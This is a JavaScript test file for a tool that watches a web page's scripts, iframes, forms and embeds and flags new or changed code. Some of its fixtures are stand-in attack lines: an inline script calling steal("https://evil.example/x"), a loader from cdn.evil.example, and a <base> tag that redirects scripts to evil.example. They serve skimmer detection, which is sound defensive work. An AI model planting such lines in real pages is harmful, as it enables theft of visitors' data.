import { beforeEach, describe, expect, it, vi } from 'vitest';
import { FakeHTMLRewriter } from '../../../test/htmlrewriter.js';
import { hostsIn, resourceKey, skeleton } from './resource-keys.js';
import { check, extractResources, MAX_RESOURCES } from './resources.js';
import { extractScriptDomains } from './scripts.js';

beforeEach(() => vi.stubGlobal('HTMLRewriter', FakeHTMLRewriter));

const key = (url) => resourceKey(new URL(url));
const PAGE = 'https://shop.example/';
const inlineOf = async (code, type = '') => (await extractResources(`<script${type}>${code}</script>`, PAGE))?.find((r) => r.kind === 'inline_script');

describe('resourceKey', () => {
  it.each([
    ['https://a.example/app.js?ver=6.4.2', 'https://a.example/app.js?ver=6.5'],
    ['https://a.example/app.js?v=1', 'https://a.example/app.js'],
    ['http://a.example/app.js?_=1700000000000', 'https://a.example/app.js?_=1700000099999'],
    ['https://a.example/app.js?nonce=abc&id=1', 'https://a.example/app.js?id=1&nonce=xyz'],
    ['https://a.example/app.3f2a9c1b.js', 'https://a.example/app.99ab01cd.js'],
    ['https://a.example/assets/index-BxY3kz9A.js', 'https://a.example/assets/index-Qw7PzLm2.js'],
    ['https://a.example/assets/index-DhGqWsKl.js', 'https://a.example/assets/index-TpRxZbNm.js'],
    ['https://a.example/_next/static/x8Kd-2_fQzAb91LmNoPqR/main.js', 'https://a.example/_next/static/Zz1-9_abCdEf23GhIjKlM/main.js'],
    ['https://a.example/jquery-3.6.0.min.js', 'https://a.example/jquery-3.7.1.min.js'],
    ['https://a.example/npm/vue@3.4.1/dist/vue.js', 'https://a.example/npm/vue@3.5.0/dist/vue.js'],
  ])('is the same for %s and %s', (a, b) => expect(key(a)).toBe(key(b)));

  it.each([
    ['https://a.example/app.js', 'https://a.example/other.js'],
    ['https://a.example/app.js', 'https://b.example/app.js'],
    ['https://www.googletagmanager.com/gtm.js?id=GTM-ABC123', 'https://www.googletagmanager.com/gtm.js?id=GTM-EVIL99'],
    ['https://a.example/bootstrapTable.js', 'https://a.example/jqueryValidate.js'],
    ['https://a.example:8443/app.js', 'https://a.example/app.js'],
  ])('differs for %s and %s', (a, b) => expect(key(a)).not.toBe(key(b)));

  it('keeps readable names readable and long addresses short', () => {
    expect(key('https://a.example/js/app.3f2a9c1b.js?v=2')).toBe('a.example/js/app.*.js');
    expect(key(`https://a.example/${'word/'.repeat(300)}`).length).toBe(500);
  });
});

describe('skeleton', () => {
  it('ignores nonces, tokens, times and white space, and sees new code', () => {
    const a = skeleton('var cfg = {"nonce":"a1b2c3d4e5","t":1700000000, u:\'x\'};\n  start(cfg);');
    expect(skeleton('var cfg = {"nonce":"ffffeeee99","t":1800000001, u:\'yy\'}; start(cfg);')).toBe(a);
    expect(skeleton('var cfg = {"nonce":"a1b2c3d4e5","t":1700000000, u:\'x\'}; start(cfg); steal();')).not.toBe(a);
  });

  it('stays fast on hostile input', () => {
    for (const text of ['\\"', '"', '"\\', "'\\'", 'a1', '\\/\\/a.']) {
      const code = text.repeat(Math.floor(256 * 1024 / text.length));
      const start = performance.now();
      skeleton(code);
      hostsIn(code);
      expect(performance.now() - start, text).toBeLessThan(1000);
    }
  });

  it('names the hosts in a script, escaped ones too', () => {
    expect(hostsIn('load("https:\\/\\/cdn.evil.example\\/x.js"); f("//b.example/y"); // comment.here')).toEqual(['b.example', 'cdn.evil.example']);
  });
});

describe('extractResources', () => {
  it('collects every kind once', async () => {
    const list = await extractResources(
      `<link rel="stylesheet" href="/s.css?v=1"><link rel="icon" href="https://img.example/i.png">
       <script src="/app.js"></script><script src="/app.js?v=2"></script>
       <script type="application/ld+json">{"a":1}</script><script>run()</script>
       <iframe src="https://video.example/embed/1"></iframe>
       <form action="/search"></form><form action="https://pay.example/a?x=1"></form>
       <embed src="https://e.example/a.swf"><object data="https://o.example/b"></object>
       <script src="blob:https://x"></script><script src="http://["></script>`,
      PAGE,
    );
    expect(list?.map((r) => `${r.kind} ${r.kind === 'inline_script' ? r.position : r.key}`)).toEqual([
      'style shop.example/s.css', 'script shop.example/app.js', 'iframe video.example/embed/1', 'form pay.example', 'embed e.example/a.swf', 'embed o.example/b', 'inline_script 4',
    ]);
  });

  it('follows <base>, and so does the script domain check', async () => {
    const html = '<base href="https://evil.example/"><script src="app.js"></script>';
    expect((await extractResources(html, PAGE))?.[0].host).toBe('evil.example');
    expect(await extractScriptDomains(html, PAGE)).toEqual(['evil.example']);
    expect((await extractResources('<base href="http://["><script src="app.js"></script>', PAGE))?.[0].host).toBe('shop.example');
  });

  it('compares inline scripts by their code, without storing it', async () => {
    const a = await inlineOf('window.cfg={"nonce":"1a2b"};init(1);', ' nonce="r4nd0m"');
    const b = await inlineOf('window.cfg={"nonce":"9z8y"};init(2);', ' nonce="0ther"');
    expect(a).toEqual(b);
    expect(JSON.stringify(a)).not.toContain('init');
    // The same beginning is the same script; its hash tells that it changed.
    const long = `${'a'.repeat(80)}();`;
    const c = await inlineOf(long);
    const d = await inlineOf(`${long}steal("https://evil.example/x")`);
    expect(d?.key).toBe(c?.key);
    expect(d?.hash).not.toBe(c?.hash);
    expect(d?.sample).toBe('evil.example');
  });

  it('knows which scripts run', async () => {
    for (const type of ['text/javascript', 'module', 'application/x-javascript', 'a1b2c3-text/javascript', 'importmap']) expect(await inlineOf('x()', ` type="${type}"`), type).toBeDefined();
    for (const type of ['application/json', 'text/template']) expect(await inlineOf('x()', ` type="${type}"`), type).toBeUndefined();
    expect((await extractResources('<script src="data:text/javascript,x()"></script>', PAGE))?.map((r) => r.kind)).toEqual(['inline_script']);
  });

  it('limits what it reads', async () => {
    const html = Array.from({ length: MAX_RESOURCES + 50 }, (_, i) => `<script src="/name${'x'.repeat(i)}.js"></script>`).join('');
    expect(await extractResources(html, PAGE)).toHaveLength(MAX_RESOURCES);
  });
});

describe('check', () => {
  it('judges only a page it could read', async () => {
    for (const response of [() => new Response('', { status: 503 }), () => Response.json({})]) {
      vi.stubGlobal('fetch', vi.fn(async () => response()));
      expect((await check({ url: PAGE })).metrics.resources).toBeNull();
    }
    vi.stubGlobal('fetch', vi.fn(async () => new Response('<p>x</p>', { headers: { 'content-type': 'text/html' } })));
    expect((await check({ url: PAGE })).metrics).toEqual({ resources: [], requests: 1 });
    vi.stubGlobal('HTMLRewriter', undefined);
    expect((await check({ url: PAGE })).metrics.resources).toBeNull();
  });
});
